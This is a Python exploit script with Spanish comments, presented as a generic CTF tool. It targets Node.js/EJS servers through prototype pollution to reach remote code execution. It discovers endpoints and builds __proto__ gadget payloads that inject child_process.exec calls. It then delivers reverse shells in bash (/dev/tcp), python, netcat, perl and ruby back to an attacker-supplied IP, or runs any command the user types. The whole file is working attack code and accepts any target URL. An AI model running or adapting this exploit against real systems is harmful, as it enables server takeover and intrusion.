#!/usr/bin/env python3
"""
Prototype Pollution to RCE - Generic Exploit
Para diferentes objetivos CTF con Node.js + EJS
"""

import requests
import json
import sys
import time

class PrototypePollutionExploit:
    def __init__(self, url, tu_ip, puerto, endpoint="/api/profile"):
        self.url = url.rstrip('/')
        self.tu_ip = tu_ip
        self.puerto = puerto
        self.endpoint = endpoint
        self.timeout = 5
        
    def test_connection(self):
        """Prueba si el objetivo está vivo"""
        try:
            r = requests.get(self.url, timeout=3)
            print(f"[+] Objetivo alcanzable: {r.status_code}")
            return True
        except:
            print(f"[-] No se puede conectar a {self.url}")
            return False
    
    def discover_endpoints(self):
        """Descubre endpoints potenciales"""
        print("\n[*] Probando endpoints comunes...")
        endpoints = [
            "/api/profile", "/profile", "/api/config", "/config",
            "/api/settings", "/settings", "/api/merge", "/merge",
            "/api/data", "/data", "/api/update", "/update"
        ]
        
        found = []
        for ep in endpoints:
            try:
                r = requests.post(f"{self.url}{ep}", 
                                 json={"test": "data"},
                                 timeout=3)
                if r.status_code != 404:
                    print(f"    [+] {ep} -> {r.status_code}")
                    found.append(ep)
            except:
                pass
        
        return found
    
    def detect_engine(self):
        """Intenta detectar el motor de plantillas"""
        print("\n[*] Detectando motor de plantillas...")
        
        # Probar diferentes payloads SSTI
        tests = [
            ("{{7*7}}", "49"),
            ("${7*7}", "49"),
            ("{{7*'7'}}", "7777777"),
            ("<%= 7*7 %>", "49")
        ]
        
        for payload, expected in tests:
            try:
                r = requests.get(f"{self.url}?test={payload}", timeout=3)
                if expected in r.text:
                    print(f"    [+] Posible SSTI detectado: {payload[:20]}")
                    return True
            except:
                pass
        
        print("    [!] No se detectó SSTI directamente")
        return False
    
    def build_payload(self, command, gadget="escape"):
        """Construye payload para contaminación"""
        
        gadgets = {
            "escape": {
                "__proto__": {
                    "client": True,
                    "escape": f"""
                        1; (()=>{{ 
                            try {{ 
                                const exec = global.process.mainModule.require('child_process').exec; 
                                exec('{command}'); 
                            }} catch(e) {{}} 
                        }})(); //
                    """
                }
            },
            "escapeFunction": {
                "__proto__": {
                    "client": True,
                    "escapeFunction": f"""
                        function(str) {{
                            require('child_process').exec('{command}');
                            return str;
                        }}
                    """
                }
            },
            "outputFunctionName": {
                "__proto__": {
                    "client": True,
                    "outputFunctionName": f"""
                        _tmp;
                        require('child_process').exec('{command}');
                        _tmp
                    """
                }
            },
            # Gadgets adicionales para otros motores
            "body": {
                "__proto__": {
                    "body": f"<script>require('child_process').exec('{command}')</script>"
                }
            },
            "template": {
                "__proto__": {
                    "template": f"{{#each}} {{@root.require('child_process').exec('{command}')}} {{/each}}"
                }
            }
        }
        
        return gadgets.get(gadget, gadgets["escape"])
    
    def exploit(self, command, gadget="escape", trigger=True):
        """Ejecuta el exploit"""
        
        payload = self.build_payload(command, gadget)
        
        try:
            # Enviar contaminación
            r1 = requests.post(
                f"{self.url}{self.endpoint}",
                data=json.dumps(payload),
                headers={'Content-Type': 'application/json'},
                timeout=self.timeout
            )
            
            print(f"    Contaminación: {r1.status_code}")
            
            if trigger:
                # Activar visitando la página
                r2 = requests.get(self.url, timeout=self.timeout)
                print(f"    Activación: {r2.status_code}")
            
            return r1.status_code in [200, 500]
            
        except requests.exceptions.Timeout:
            print(f"    [!] Timeout - Posible éxito!")
            return True
        except Exception as e:
            print(f"    Error: {e}")
            return False
    
    def reverse_shell(self, shell_type="bash"):
        """Obtiene reverse shell"""
        
        commands = {
            "bash": f"bash -c \"bash -i >& /dev/tcp/{self.tu_ip}/{self.puerto} 0>&1\"",
            "python": f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{self.tu_ip}\",{self.puerto}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'",
            "nc": f"nc -e /bin/bash {self.tu_ip} {self.puerto}",
            "perl": f"perl -e 'use Socket;$i=\"{self.tu_ip}\";$p={self.puerto};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'",
            "ruby": f"ruby -rsocket -e 'c=TCPSocket.new(\"{self.tu_ip}\",{self.puerto});while(cmd=c.gets);IO.popen(cmd,\"r\"){{|io|c.print io.read}}end'"
        }
        
        command = commands.get(shell_type, commands["bash"])
        print(f"\n[*] Enviando payload: {shell_type}")
        
        return self.exploit(command)
    
    def auto_scan(self):
        """Escaneo automático de vulnerabilidad"""
        print("\n" + "="*60)
        print("[*] MODO AUTO-SCAN - Buscando vector de ataque")
        print("="*60)
        
        # 1. Probar endpoints
        endpoints = self.discover_endpoints()
        if not endpoints:
            print("[!] No se encontraron endpoints. Usando /api/profile por defecto")
            endpoints = ["/api/profile"]
        
        # 2. Probar diferentes gadgets
        gadgets = ["escape", "escapeFunction", "outputFunctionName"]
        
        for endpoint in endpoints:
            self.endpoint = endpoint
            print(f"\n[*] Probando endpoint: {endpoint}")
            
            for gadget in gadgets:
                print(f"    Gadget: {gadget}")
                
                # Comando de prueba (crea archivo)
                test_cmd = "touch /tmp/pollution_test_" + str(int(time.time()))
                success = self.exploit(test_cmd, gadget, trigger=True)
                
                if success:
                    print(f"    [!] ¡POSIBLE VULNERABILIDAD! {endpoint} / {gadget}")
                    return True
                
                time.sleep(0.5)
        
        return False

def main():
    print("""
╔═══════════════════════════════════════════════════════════╗
║     Prototype Pollution - Generic Exploit for CTF        ║
║     Node.js + EJS Prototype to RCE                       ║
╚═══════════════════════════════════════════════════════════╝
    """)
    
    # Configuración
    url = input("[?] URL objetivo (http://target.com): ").strip()
    tu_ip = input("[?] Tu IP para reverse shell: ").strip()
    puerto = input("[?] Puerto (4444): ").strip() or "4444"
    
    exploit = PrototypePollutionExploit(url, tu_ip, int(puerto))
    
    # Probar conexión
    if not exploit.test_connection():
        print("[-] No se puede conectar al objetivo")
        sys.exit(1)
    
    # Menú
    while True:
        print("\n" + "="*50)
        print("[1] Auto-scan (detectar vulnerabilidad)")
        print("[2] Reverse Shell (bash)")
        print("[3] Reverse Shell (python)")
        print("[4] Reverse Shell (nc)")
        print("[5] Ejecutar comando personalizado")
        print("[6] Configurar endpoint manual")
        print("[0] Salir")
        
        option = input("\n[?] Opción: ").strip()
        
        if option == "0":
            break
        elif option == "1":
            exploit.auto_scan()
        elif option == "2":
            exploit.reverse_shell("bash")
        elif option == "3":
            exploit.reverse_shell("python")
        elif option == "4":
            exploit.reverse_shell("nc")
        elif option == "5":
            cmd = input("[?] Comando: ").strip()
            exploit.exploit(cmd)
        elif option == "6":
            new_ep = input("[?] Nuevo endpoint (ej: /api/update): ").strip()
            exploit.endpoint = new_ep
            print(f"[+] Endpoint cambiado a: {new_ep}")
        
        print("\n[!] Revisa tu listener: nc -lvnp", puerto)

if __name__ == "__main__":
    main()
